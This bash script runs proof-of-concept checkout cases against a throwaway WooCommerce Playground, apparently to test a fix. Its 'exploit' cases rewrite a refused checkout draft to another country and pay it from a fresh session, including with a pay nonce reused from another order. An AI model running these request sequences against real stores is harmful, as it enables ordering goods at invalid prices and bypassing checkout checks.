#!/usr/bin/env bash
# Draft-then-pay proof over real HTTP against a throwaway Playground (run.sh). Each case prints one JSON line.
# usage: pay.sh <base url> <set old|new> <case>   cases: exploit_storeapi exploit_orderpay exploit_orderpay_nonce gb nl gb_coupon retry_storeapi retry_orderpay
#        admin_storeapi admin_orderpay      (synthetic products only; never the live store)
set -euo pipefail
B=${1:?}; SET=${2:?}; CASE=${3:?}
Q="set=$SET&noship=1"
ROOT=$(mktemp -d); trap 'rm -rf "$ROOT"' EXIT
new_session() { J=$(mktemp -d -p "$ROOT"); NONCE=; TOKEN=; api "$B/wp-json/wc/store/v1/cart?$Q" -o /dev/null; NONCE=$(hdr nonce); TOKEN=$(hdr cart-token); }
api() { curl -s -m 600 -b "$J/c" -c "$J/c" -D "$J/h" -H "Content-Type: application/json" -H "Nonce: ${NONCE:-}" -H "Cart-Token: ${TOKEN:-}" "$@" || true; }
hdr() { grep -i "^$1:" "$J/h" | tail -1 | cut -d' ' -f2- | tr -d '\r'; }
pc() { case $1 in NL) echo "1012 JS";; GB) echo "EC1A 1BB";; *) echo "10115";; esac; }
addr() { printf '{"first_name":"T","last_name":"T","address_1":"1 Test St","city":"Test","postcode":"%s","country":"%s","email":"%s","phone":"1"}' "$(pc "$1")" "$1" "${2-t@example.test}"; }
field() { { grep -o "\"$1\":\"\\?[^\",}]*" | head -1 | sed "s/\"$1\":\"\\?//"; } || true; }
dp() { curl -s -m 600 "$B/?dp=$1&$Q${2:+&$2}" || true; }
pid() { curl -s -m 600 "$B/?dp=ids&$Q" | grep -o "\"$1\":[0-9]*" | cut -d: -f2; }
customer() { api -X POST "$B/wp-json/wc/store/v1/cart/update-customer?$Q" -d "{\"billing_address\":$(addr "$1"),\"shipping_address\":$(addr "$1")}" -o /dev/null; }
add() { api -X POST "$B/wp-json/wc/store/v1/cart/add-item?$Q" -d "{\"id\":$1,\"quantity\":10}" -o /dev/null -w "%{http_code}"; }
checkout() {   # checkout <country> [email] -> "<http status> <error code> <order id>"
	local out body
	out=$(api -X POST "$B/wp-json/wc/store/v1/checkout?$Q" -d "{\"billing_address\":$(addr "$1" "${2-t@example.test}"),\"shipping_address\":$(addr "$1" "${2-t@example.test}"),\"payment_method\":\"cod\"}" -w "\n%{http_code}")
	body=$(printf '%s' "$out" | head -n -1)
	local code; code=$(printf '%s' "$body" | grep -o '"code":"[a-z_]*"' | head -1 | cut -d'"' -f4 || true)
	echo "$(printf '%s' "$out" | tail -1) ${code:--} $(printf '%s' "$body" | field order_id)"
}
pay_storeapi() {   # pay_storeapi <order id> <key> <country> -> "<http status> <code>"   (a fresh session, not the one that made the order)
	new_session
	local out
	out=$(api -X POST "$B/wp-json/wc/store/v1/checkout/$1?$Q" -d "{\"key\":\"$2\",\"billing_email\":\"t@example.test\",\"billing_address\":$(addr "$3"),\"shipping_address\":$(addr "$3"),\"payment_method\":\"cod\"}" -w "\n%{http_code}")
	local code; code=$(printf '%s' "$out" | head -n -1 | grep -o '"code":"[a-z_]*"' | head -1 | cut -d'"' -f4 || true)
	echo "$(printf '%s' "$out" | tail -1) ${code:--}"
}
pay_orderpay() {   # pay_orderpay <pay url> -> "<http status of the pay POST> <first error notice or ->"   (classic order-pay page, fresh session)
	J=$(mktemp -d -p "$ROOT"); NONCE=; TOKEN=
	local url="$1&$Q" page nonce vn code
	local first="$url"; [ -n "${NONCE_FROM:-}" ] && first="$NONCE_FROM&$Q"
	page=$(curl -s -m 600 -b "$J/c" -c "$J/c" "$first")
	vn=$(printf '%s' "$page" | grep -o 'name="check_submission" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//' || true)
	if [ -n "$vn" ]; then
		page=$(curl -s -m 600 -b "$J/c" -c "$J/c" --data-urlencode "email=t@example.test" --data-urlencode "check_submission=$vn" "$first")
	fi
	nonce=$(printf '%s' "$page" | grep -o 'name="woocommerce-pay-nonce" value="[^"]*"' | head -1 | sed 's/.*value="//;s/"//' || true)
	[ -z "$nonce" ] && { echo "page_no_form $(printf '%s' "$page" | grep -o 'woocommerce-error[^<]*<[^>]*>[^<]*' | head -1 | sed 's/.*>//' | tr ' ' '_' | cut -c1-80)"; return; }
	code=$(curl -s -m 600 -b "$J/c" -c "$J/c" -o "$J/r" -w "%{http_code}" --data-urlencode "woocommerce_pay=1" --data-urlencode "payment_method=cod" \
		--data-urlencode "woocommerce-pay-nonce=$nonce" --data-urlencode "terms=on" --data-urlencode "terms-field=1" "$url")
	echo "$code $(grep -o 'woocommerce-error[^<]*<[^>]*>[^<]*' "$J/r" | head -1 | sed 's/.*>//' | tr ' ' '_' | cut -c1-80 || echo -)"
}
emit() { printf '{"set":"%s","case":"%s",%s,"order_before":%s,"order_after":%s}\n' "$SET" "$CASE" "$1" "${2:-null}" "$(dp order "id=$3")"; }
P_B=$(pid B_uk_and_nl_priced); P_D=$(pid D_uk_priced_no_nl)

case $CASE in
exploit_storeapi|exploit_orderpay)
	# a refused GB checkout leaves a saved checkout-draft; the delivery is then switched to the NL and PUT /checkout rewrites the draft (NL
	# delivery, a line with no NL price kept at the GB price); the draft is paid from a fresh session
	new_session; customer GB; add "$P_B" >/dev/null; add "$P_D" >/dev/null
	read -r C1 E1 _ <<<"$(checkout GB "")"
	OID=$(api "$B/wp-json/wc/store/v1/checkout?$Q" | field order_id)   # the saved draft (its key is in the same response)
	customer NL
	PUT=$(api -X PUT "$B/wp-json/wc/store/v1/checkout?$Q" -d "{\"billing_address\":$(addr NL ""),\"shipping_address\":$(addr NL "")}" -o /dev/null -w "%{http_code}")
	BEFORE=$(dp order "id=$OID"); KEY=$(printf '%s' "$BEFORE" | field key); URL=$(printf '%s' "$BEFORE" | field pay_url | sed 's#\\/#/#g')
	if [ "$CASE" = exploit_storeapi ]; then read -r S E <<<"$(pay_storeapi "$OID" "$KEY" NL)"; else read -r S E <<<"$(pay_orderpay "$URL")"; fi
	emit "\"refused_checkout\":\"$C1 $E1\",\"put_status\":$PUT,\"pay\":\"$S ${E:-}\"" "$BEFORE" "$OID";;
exploit_orderpay_nonce)
	# as exploit_orderpay, but the pay form is POSTed straight to the draft's pay URL with a pay nonce taken from another order's page
	new_session; customer GB; add "$P_B" >/dev/null; add "$P_D" >/dev/null
	read -r C1 E1 _ <<<"$(checkout GB "")"
	OID=$(api "$B/wp-json/wc/store/v1/checkout?$Q" | field order_id)
	customer NL
	PUT=$(api -X PUT "$B/wp-json/wc/store/v1/checkout?$Q" -d "{\"billing_address\":$(addr NL ""),\"shipping_address\":$(addr NL "")}" -o /dev/null -w "%{http_code}")
	BEFORE=$(dp order "id=$OID"); URL=$(printf '%s' "$BEFORE" | field pay_url | sed 's#\\/#/#g')
	OTHER=$(dp adminorder | field pay_url | sed 's#\\/#/#g')
	read -r S E <<<"$(NONCE_FROM="$OTHER" pay_orderpay "$URL")"
	emit "\"refused_checkout\":\"$C1 $E1\",\"put_status\":$PUT,\"pay\":\"$S ${E:-}\"" "$BEFORE" "$OID";;
gb|nl|gb_coupon)
	CC=GB; [ "$CASE" = nl ] && CC=NL
	new_session; customer "$CC"; add "$P_B" >/dev/null
	[ "$CASE" = gb_coupon ] && api -X POST "$B/wp-json/wc/store/v1/cart/apply-coupon?$Q" -d '{"code":"tenoff"}' -o /dev/null
	read -r S E OID <<<"$(checkout "$CC")"
	emit "\"checkout\":\"$S ${E:-}\"" null "${OID:-0}";;
retry_storeapi|retry_orderpay)
	# a GB checkout whose payment failed, the shelf price raised since (daily Set Prices); paid again from a fresh session
	new_session; customer GB; add "$P_B" >/dev/null
	read -r S0 _ OID <<<"$(checkout GB)"
	BEFORE=$(dp fail "id=$OID&bump=1"); KEY=$(printf '%s' "$BEFORE" | field key); URL=$(printf '%s' "$BEFORE" | field pay_url | sed 's#\\/#/#g')
	if [ "$CASE" = retry_storeapi ]; then read -r S E <<<"$(pay_storeapi "$OID" "$KEY" GB)"; else read -r S E <<<"$(pay_orderpay "$URL")"; fi
	dp unbump "id=$OID" >/dev/null
	emit "\"first_checkout\":\"$S0\",\"pay\":\"$S ${E:-}\"" "$BEFORE" "$OID";;
admin_storeapi|admin_orderpay)
	BEFORE=$(dp adminorder); OID=$(printf '%s' "$BEFORE" | field id); KEY=$(printf '%s' "$BEFORE" | field key); URL=$(printf '%s' "$BEFORE" | field pay_url | sed 's#\\/#/#g')
	if [ "$CASE" = admin_storeapi ]; then
		new_session; customer NL; add "$P_B" >/dev/null   # an unrelated basket in the paying session
		read -r S E <<<"$(pay_storeapi "$OID" "$KEY" GB)"
	else read -r S E <<<"$(pay_orderpay "$URL")"; fi
	emit "\"pay\":\"$S ${E:-}\"" "$BEFORE" "$OID";;
classic_gb|classic_nl|classic_nl_no_nl_price|classic_gb_cart_fault)
	# the classic (shortcode) checkout: basket built with ?add-to-cart, placed with POST ?wc-ajax=checkout
	CC=GB; PID=$P_B; EXTRA=
	case $CASE in classic_nl) CC=NL;; classic_nl_no_nl_price) CC=NL; PID=$P_D;; classic_gb_cart_fault) EXTRA="&dp_cartprice=1";; esac
	J=$(mktemp -d -p "$ROOT")
	c() { curl -s -m 600 -b "$J/c" -c "$J/c" "$@" || true; }
	c -o /dev/null "$B/?add-to-cart=$PID&quantity=10&$Q$EXTRA"
	N=$(c "$B/?dp=nonce&$Q$EXTRA" | field nonce)
	BEFORE_ID=$(dp lastorder | field id)
	R=$(c "$B/?wc-ajax=checkout&$Q$EXTRA" --data-urlencode "billing_first_name=T" --data-urlencode "billing_last_name=T" \
		--data-urlencode "billing_country=$CC" --data-urlencode "billing_address_1=1 Test St" --data-urlencode "billing_city=Test" \
		--data-urlencode "billing_postcode=$(pc "$CC")" --data-urlencode "billing_phone=1" --data-urlencode "billing_email=t@example.test" \
		--data-urlencode "payment_method=cod" --data-urlencode "terms=on" --data-urlencode "woocommerce-process-checkout-nonce=$N")
	RES=$(printf '%s' "$R" | field result)
	MSG=$(printf '%s' "$R" | PYTHONIOENCODING=utf-8 python -c "import sys,json,re,html;t=sys.stdin.read();d=json.loads(t) if t.strip().startswith('{') else {};print(html.unescape(re.sub(r'\s+',' ',re.sub('<[^>]+>',' ',d.get('messages','')))).strip()[:200])" || true)
	AFTER=$(dp lastorder); AID=$(printf '%s' "$AFTER" | field id)
	[ "$AID" = "$BEFORE_ID" ] && AID=0
	printf '{"set":"%s","case":"%s","country":"%s","result":"%s","message":"%s","order_before":null,"order_after":%s}\n' "$SET" "$CASE" "$CC" "$RES" \
		"$(printf '%s' "$MSG" | tr -d '"\\')" "$( [ "$AID" = 0 ] && echo null || dp order "id=$AID")";;
*) echo "unknown case $CASE" >&2; exit 2;;
esac
